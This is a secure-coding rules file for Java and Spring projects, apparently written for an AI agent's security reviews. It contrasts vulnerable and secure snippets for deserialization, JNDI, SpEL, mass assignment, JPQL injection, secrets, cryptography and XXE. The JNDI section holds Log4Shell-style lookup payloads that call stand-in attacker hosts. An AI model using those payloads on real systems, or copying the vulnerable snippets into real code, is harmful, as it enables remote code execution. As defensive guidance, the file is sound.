# Java Security Rules

Language-specific security vulnerabilities and secure patterns for Java projects (Spring Boot, Jakarta EE).

**Scope**: Java 17+ with Spring Boot, Spring Security, JPA/Hibernate
**Read when**: a security review (`/security`, the `security-auditor` agent), Spring Security or auth configuration, and code that deserializes, parses XML, evaluates expressions, builds queries or handles keys and secrets from untrusted input. Not auto-loaded (`standards/`).

## Dangerous Patterns - Never Use with Untrusted Input

### Deserialization (`strict`)

Java deserialization is one of the most exploited vulnerability classes in enterprise software.

```java
// VULNERABLE: Native Java deserialization → RCE
ObjectInputStream ois = new ObjectInputStream(userInputStream);
Object obj = ois.readObject();  // Attacker controls the stream → RCE

// VULNERABLE: XMLDecoder
XMLDecoder decoder = new XMLDecoder(userInputStream);
Object obj = decoder.readObject();  // RCE

// VULNERABLE: SnakeYAML without safe constructor
Yaml yaml = new Yaml();
Object obj = yaml.load(userInput);  // RCE via !!javax.script.ScriptEngineManager

// SECURE: JSON only (Jackson, Gson)
ObjectMapper mapper = new ObjectMapper();
UserDTO dto = mapper.readValue(userInput, UserDTO.class);  // Type-safe

// SECURE: If native deserialization is unavoidable, use allowlists
ObjectInputFilter filter = ObjectInputFilter.Config.createFilter(
    "com.myapp.dto.*;!*"  // Only allow specific packages
);
ois.setObjectInputFilter(filter);

// SECURE: SnakeYAML with safe constructor
Yaml yaml = new Yaml(new SafeConstructor());
Map<String, Object> data = yaml.load(userInput);
```

**The rule**: Never deserialize untrusted data with `ObjectInputStream`, `XMLDecoder`, or unconfigured `Yaml`. Use JSON (Jackson/Gson) with typed DTOs.

### JNDI Injection (`strict`)

The Log4Shell family of vulnerabilities.

```java
// VULNERABLE: JNDI lookup with user input
InitialContext ctx = new InitialContext();
ctx.lookup(userInput);  // ldap://attacker.com/exploit → RCE

// VULNERABLE: Log4j interpolation (pre-2.17.1)
logger.info("User logged in: " + userInput);  // ${jndi:ldap://evil.com/a}

// SECURE: Ensure Log4j 2.17.1+ and disable lookups
// log4j2.properties
log4j2.formatMsgNoLookups=true

// SECURE: Never pass user input to JNDI lookups
// If JNDI is needed, use allowlisted names only
private static final Set<String> ALLOWED_NAMES = Set.of("java:comp/env/jdbc/mydb");
if (!ALLOWED_NAMES.contains(name)) {
    throw new SecurityException("JNDI name not in allowlist");
}
```

### Expression Language Injection (`strict`)

```java
// VULNERABLE: Spring EL with user input
ExpressionParser parser = new SpelExpressionParser();
Expression exp = parser.parseExpression(userInput);  // RCE
Object result = exp.getValue();

// VULNERABLE: JSP EL injection
<c:out value="${userInput}" />  // If unescaped

// SECURE: Never evaluate user input as SpEL
// If dynamic expressions are needed, use a restricted context
SimpleEvaluationContext context = SimpleEvaluationContext.forReadOnlyDataBinding().build();
Object result = exp.getValue(context, targetObject);  // Restricted
```

---

## Spring Security

### Authentication Configuration (`strict`)

```java
// SECURE: Spring Security 6+ configuration
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .requestMatchers("/api/admin/**").hasRole("ADMIN")
                .requestMatchers("/api/**").authenticated()
                .anyRequest().denyAll()  // Deny by default, not permitAll
            )
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.STATELESS)  // For API
            )
            .headers(headers -> headers
                .contentTypeOptions(Customizer.withDefaults())
                .frameOptions(frame -> frame.deny())
                .httpStrictTransportSecurity(hsts -> hsts
                    .maxAgeInSeconds(31536000)
                    .includeSubDomains(true)
                )
            );
        return http.build();
    }

    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder(12);  // Cost factor 12
    }
}
```

**Avoid**: `.anyRequest().permitAll()`, disabling CSRF without justification, `SessionCreationPolicy.ALWAYS` for APIs.

### Method-Level Authorization (`strict`)

```java
// SECURE: Method-level security with ownership check
@Service
public class OrderService {

    @PreAuthorize("hasRole('ADMIN') or #userId == authentication.principal.id")
    public Order getOrder(Long orderId, Long userId) {
        Order order = orderRepository.findById(orderId)
            .orElseThrow(() -> new ResourceNotFoundException("Order not found"));
        if (!order.getUserId().equals(userId)) {
            throw new AccessDeniedException("Not your order");
        }
        return order;
    }

    @PreAuthorize("hasRole('ADMIN')")
    public void deleteOrder(Long orderId) {
        orderRepository.deleteById(orderId);
    }
}
```

---

## Mass Assignment (Spring)

### Use DTOs, Never Bind to Entities (`strict`)

```java
// VULNERABLE: Binding request directly to entity
@PatchMapping("/users/{id}")
public User updateUser(@PathVariable Long id, @RequestBody User user) {
    return userRepository.save(user);  // Attacker controls every field
}

// VULNERABLE: BeanUtils copies ALL matching properties
@PatchMapping("/users/{id}")
public User updateUser(@PathVariable Long id, @RequestBody Map<String, Object> body) {
    User user = userRepository.findById(id).orElseThrow();
    BeanUtils.copyProperties(body, user);  // is_admin, role, balance all writable
    return userRepository.save(user);
}

// SECURE: Explicit DTO with only allowed fields
public record UserUpdateDTO(
    @Size(max = 50) String name,
    @Email String email,
    @Size(max = 500) String bio
    // role, isAdmin, balance NOT present
) {}

@PatchMapping("/users/{id}")
public ResponseEntity<UserDTO> updateUser(
    @PathVariable Long id,
    @Valid @RequestBody UserUpdateDTO dto,
    @AuthenticationPrincipal UserDetails principal
) {
    User user = userRepository.findById(id).orElseThrow();
    if (!user.getUsername().equals(principal.getUsername())) {
        throw new AccessDeniedException("Not authorized");
    }
    if (dto.name() != null) user.setName(dto.name());
    if (dto.email() != null) user.setEmail(dto.email());
    if (dto.bio() != null) user.setBio(dto.bio());
    return ResponseEntity.ok(userMapper.toDTO(userRepository.save(user)));
}
```

---

## JPA / Hibernate

### SQL Injection in JPA (`strict`)

```java
// VULNERABLE: String concatenation in JPQL
@Repository
public class UserRepository {
    public List<User> search(String name) {
        String jpql = "SELECT u FROM User u WHERE u.name = '" + name + "'";  // SQLi
        return em.createQuery(jpql, User.class).getResultList();
    }
}

// VULNERABLE: Native query with concatenation
@Query(value = "SELECT * FROM users WHERE name = '" + "#{#name}" + "'", nativeQuery = true)
List<User> findByName(String name);

// SECURE: Parameterized JPQL
@Query("SELECT u FROM User u WHERE u.name = :name")
List<User> findByName(@Param("name") String name);

// SECURE: Criteria API (auto-parameterized)
CriteriaBuilder cb = em.getCriteriaBuilder();
CriteriaQuery<User> cq = cb.createQuery(User.class);
Root<User> root = cq.from(User.class);
cq.where(cb.equal(root.get("name"), name));

// SECURE: Spring Data method names (auto-parameterized)
List<User> findByNameContainingIgnoreCase(String name);
```

---

## Configuration & Secrets

### application.properties Security (`strict`)

```properties
# Production settings
server.error.include-stacktrace=never
server.error.include-message=never
server.error.include-binding-errors=never
spring.jpa.show-sql=false
spring.jpa.open-in-view=false
management.endpoints.web.exposure.include=health,info
management.endpoint.env.enabled=false

# Force HTTPS
server.ssl.enabled=true
security.require-ssl=true

# Session security
server.servlet.session.cookie.secure=true
server.servlet.session.cookie.http-only=true
server.servlet.session.timeout=30m
```

### Secrets Management (`strict`)

```java
// VULNERABLE: Hardcoded credentials
@Value("${db.password:MyP@ssw0rd}")  // Default is a real password
private String dbPassword;

// SECURE: Externalized, no defaults for secrets
@Value("${db.password}")  // Fails fast if missing - good
private String dbPassword;

// SECURE: Spring Cloud Vault integration
@Configuration
public class VaultConfig {
    @Bean
    public VaultTemplate vaultTemplate(VaultEndpoint endpoint, ClientAuthentication auth) {
        return new VaultTemplate(endpoint, auth);
    }
}
// application.yml
// spring.cloud.vault.uri: https://vault.example.com
// spring.cloud.vault.authentication: KUBERNETES
```

---

## Common Java Pitfalls

### Cryptography (`strict`)

```java
// VULNERABLE: Weak random
Random random = new Random();
String token = Long.toHexString(random.nextLong());  // Predictable

// VULNERABLE: ECB mode
Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");  // Patterns visible

// VULNERABLE: MD5/SHA1 for passwords
MessageDigest md = MessageDigest.getInstance("MD5");
byte[] hash = md.digest(password.getBytes());

// SECURE: SecureRandom for tokens
SecureRandom sr = new SecureRandom();
byte[] token = new byte[32];
sr.nextBytes(token);

// SECURE: AES-GCM (authenticated encryption)
Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");

// SECURE: BCrypt for passwords
BCryptPasswordEncoder encoder = new BCryptPasswordEncoder(12);
String hash = encoder.encode(password);
```

### XXE Prevention (`strict`)

```java
// VULNERABLE: Default XML parser allows XXE
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(userInput);  // XXE: reads local files, SSRF

// SECURE: Disable external entities
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

---

## Quick Reference - Java Red Flags

| Pattern | Risk | Fix |
|---------|------|-----|
| `ObjectInputStream.readObject()` | RCE | Use Jackson/Gson with typed DTOs |
| `XMLDecoder` | RCE | Use Jackson XML or JAXB |
| `new Yaml().load()` (SnakeYAML) | RCE | Use `new Yaml(new SafeConstructor())` |
| `SpelExpressionParser.parseExpression(userInput)` | RCE | Never evaluate user input as SpEL |
| `ctx.lookup(userInput)` (JNDI) | RCE | Allowlist JNDI names |
| `BeanUtils.copyProperties(request, entity)` | Mass assignment | Use explicit DTOs |
| `@RequestBody Entity` (JPA entity) | Mass assignment | Use DTO records |
| `"SELECT ... " + userInput` (JPQL) | SQL injection | Use `@Param` + named params |
| `new Random()` for security | Predictable tokens | Use `SecureRandom` |
| `Cipher.getInstance("AES/ECB/...")` | Weak encryption | Use `AES/GCM/NoPadding` |
| `MessageDigest.getInstance("MD5")` | Weak hashing | Use `BCryptPasswordEncoder` |
| `DocumentBuilderFactory` defaults | XXE | Disable external entities |
| `.anyRequest().permitAll()` | Open access | Use `.denyAll()` as default |
| `server.error.include-stacktrace=always` | Info disclosure | Set to `never` |

## References

- OWASP Java Security Cheat Sheet
- Spring Security Reference Documentation
- SpotBugs / Find Security Bugs rule set
- CWE-502 (Deserialization of Untrusted Data)
